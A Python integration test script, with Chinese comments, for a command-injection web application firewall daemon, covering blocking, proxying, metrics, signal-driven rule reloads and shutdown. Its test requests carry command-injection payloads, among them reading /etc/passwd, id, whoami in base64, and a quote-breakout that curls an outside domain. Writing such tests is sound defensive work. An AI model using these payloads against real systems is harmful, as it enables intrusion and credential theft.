#!/usr/bin/env python3
"""cmdi_wafd 集成测试：放行/拦截（query/JSON/分块）、反代、指标、热加载（成功/失败保留旧规则）、优雅退出。

用法：python3 tools/test_service.py <cmdi_wafd> <rules.blob>
"""
import http.client
import http.server
import json
import os
import shutil
import signal
import socket
import subprocess
import sys
import tempfile
import threading
import time
from pathlib import Path


def free_port() -> int:
    s = socket.socket()
    s.bind(("127.0.0.1", 0))
    p = s.getsockname()[1]
    s.close()
    return p


class BackendHandler(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        body = b"backend-ok"
        self.send_response(200)
        self.send_header("Content-Type", "text/plain")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, *a):
        pass


def request(port, method, path, body=None, headers=None, timeout=3):
    c = http.client.HTTPConnection("127.0.0.1", port, timeout=timeout)
    try:
        c.request(method, path, body=body, headers=headers or {})
        r = c.getresponse()
        data = r.read()
        return r.status, data
    finally:
        c.close()


def main():
    if len(sys.argv) < 3:
        print("usage: test_service.py <cmdi_wafd> <rules.blob>", file=sys.stderr)
        return 2
    wafd, blob = sys.argv[1], sys.argv[2]
    tmpdir = Path(tempfile.mkdtemp(prefix="wafd_test_"))
    rl_blob = tmpdir / "rules.blob"
    shutil.copy(blob, rl_blob)
    log_path = tmpdir / "wafd.log"

    backend_port = free_port()
    httpd = http.server.ThreadingHTTPServer(("127.0.0.1", backend_port), BackendHandler)
    t = threading.Thread(target=httpd.serve_forever, daemon=True)
    t.start()

    # free_port() 释放端口到 wafd 实际 bind 之间存在竞争窗口：若 wafd 提前退出
    # （bind 失败）或健康检查始终未就绪，换新端口重试，避免把环境竞争误报成功能失败。
    srv = None
    port = 0
    ready = False
    for _ in range(3):
        port = free_port()
        srv = subprocess.Popen([wafd, "-r", str(rl_blob), "-l", f"127.0.0.1:{port}",
                                "-b", f"127.0.0.1:{backend_port}", "--workers", "4",
                                "--log", str(log_path)],
                               stdout=subprocess.DEVNULL, stderr=subprocess.PIPE)
        for _ in range(60):
            if srv.poll() is not None:
                break
            try:
                st, _ = request(port, "GET", "/healthz", timeout=0.5)
                if st == 200:
                    ready = True
                    break
            except OSError:
                time.sleep(0.05)
        if ready:
            break
        if srv.poll() is None:
            srv.terminate()
        srv.wait(timeout=3)
    if not ready:
        print("FAIL  service failed to become ready on 3 ports", file=sys.stderr)
        return 1
    fails = 0

    def check(name, cond, detail=""):
        nonlocal fails
        print(("PASS" if cond else "FAIL") + f"  {name}" + (f"  [{detail}]" if detail and not cond else ""))
        if not cond:
            fails += 1

    try:
        st, data = request(port, "GET", "/hello?x=1")
        check("allow proxies to backend", st == 200 and data == b"backend-ok", f"{st} {data[:60]}")
        st, data = request(port, "GET", "/?q=1%3Bcat%20%2Fetc%2Fpasswd")
        ok = st == 403 and b"command_injection_blocked" in data and b"125" in data
        check("block query cmd injection", ok, f"{st} {data[:80]}")
        st, data = request(port, "POST", "/api", body=json.dumps({"cmd": "x;id"}),
                           headers={"Content-Type": "application/json"})
        check("block JSON cmd injection", st == 403 and b"\"cmd\":\"id\"" in data, f"{st} {data[:80]}")
        # 分块传输：q=1;touch /tmp/x（25 字节）
        body = b"q=1%3Btouch+%2Ftmp%2Fx"
        raw = (b"POST /c HTTP/1.1\r\nHost: a\r\nTransfer-Encoding: chunked\r\n"
               b"Content-Type: application/x-www-form-urlencoded\r\nConnection: close\r\n\r\n"
               + ("%x\r\n" % len(body)).encode() + body + b"\r\n0\r\n\r\n")
        s = socket.create_connection(("127.0.0.1", port), timeout=3)
        s.sendall(raw)
        resp = b""
        s.settimeout(2)
        try:
            while True:
                d = s.recv(4096)
                if not d:
                    break
                resp += d
        except OSError:
            pass
        s.close()
        check("block chunked body", b"403 Forbidden" in resp and b"\"score\":75" in resp, resp[:80])

        # base64 载荷（JSON 值内 base64("1 || whoami || ")）
        st, data = request(port, "POST", "/api", body=json.dumps({"id": "MSB8fCB3aG9hbWkgfHwg"}),
                           headers={"Content-Type": "application/json"})
        check("block base64 payload", st == 403 and b"\"cmd\":\"whoami\"" in data and b"\"score\":85" in data,
              f"{st} {data[:80]}")
        # 引号跳脱 + 裸域名外联（JSON 值 aaaa'|curl acs.azlvnac6.xaliyun.com|'）
        st, data = request(port, "POST", "/api",
                           body=json.dumps({"AppId": "aaaa'|curl acs.azlvnac6.xaliyun.com|'"}),
                           headers={"Content-Type": "application/json"})
        check("block quote-breakout curl", st == 403 and b"\"cmd\":\"curl\"" in data and b"\"score\":100" in data,
              f"{st} {data[:80]}")
        # 规则表外命令 + 系统敏感路径（V3.4 未知命令语义）：q=1; mytool /etc/passwd
        st, data = request(port, "GET", "/?q=1%3Bmytool%20%2Fetc%2Fpasswd")
        check("block unknown-cmd sensitive arg", st == 403 and b"\"cmd\":\"mytool\"" in data and b"\"score\":100" in data,
              f"{st} {data[:80]}")

        st, data = request(port, "GET", "/healthz")
        hj = json.loads(data)
        check("healthz reports rules/version", st == 200 and hj["api"] == 4 and hj["rules"] >= 400, data[:80])

        st, data = request(port, "GET", "/metrics")
        txt = data.decode()
        check("metrics counts blocks", st == 200 and "cmdi_blocked_total 6" in txt, txt[:120])

        # 热加载成功
        srv.send_signal(signal.SIGHUP)
        time.sleep(0.3)
        st, data = request(port, "GET", "/metrics")
        txt = data.decode()
        check("SIGHUP reload success", "cmdi_rule_reloads_total 1" in txt, txt[:120])
        st, data = request(port, "GET", "/hello")
        check("service continues after reload", st == 200 and data == b"backend-ok", f"{st} {data[:40]}")

        # 热加载失败：保留旧规则
        rl_blob.write_bytes(b"corrupted-blob")
        srv.send_signal(signal.SIGHUP)
        time.sleep(0.3)
        st, data = request(port, "GET", "/metrics")
        txt = data.decode()
        check("bad reload rejected & old rules kept",
              "cmdi_rule_reload_failures_total 1" in txt and "cmdi_rule_reloads_total 1" in txt, txt[:160])
        st, data = request(port, "GET", "/hello")
        check("service continues after bad reload", st == 200 and data == b"backend-ok", f"{st} {data[:40]}")

        # 优雅退出
        srv.send_signal(signal.SIGTERM)
        try:
            rc = srv.wait(timeout=5)
        except subprocess.TimeoutExpired:
            rc = -999
        check("graceful SIGTERM exit 0", rc == 0, f"rc={rc}")
        logtxt = log_path.read_text(errors="replace") if log_path.exists() else ""
        check("structured JSON access log", '"ev":"request"' in logtxt and '"ev":"stopped"' in logtxt, logtxt[:120])
    finally:
        if srv.poll() is None:
            srv.kill()
        httpd.shutdown()
        shutil.rmtree(tmpdir, ignore_errors=True)
    print(f"service tests: {'OK' if fails == 0 else f'{fails} FAILED'}")
    return 1 if fails else 0


if __name__ == "__main__":
    sys.exit(main())
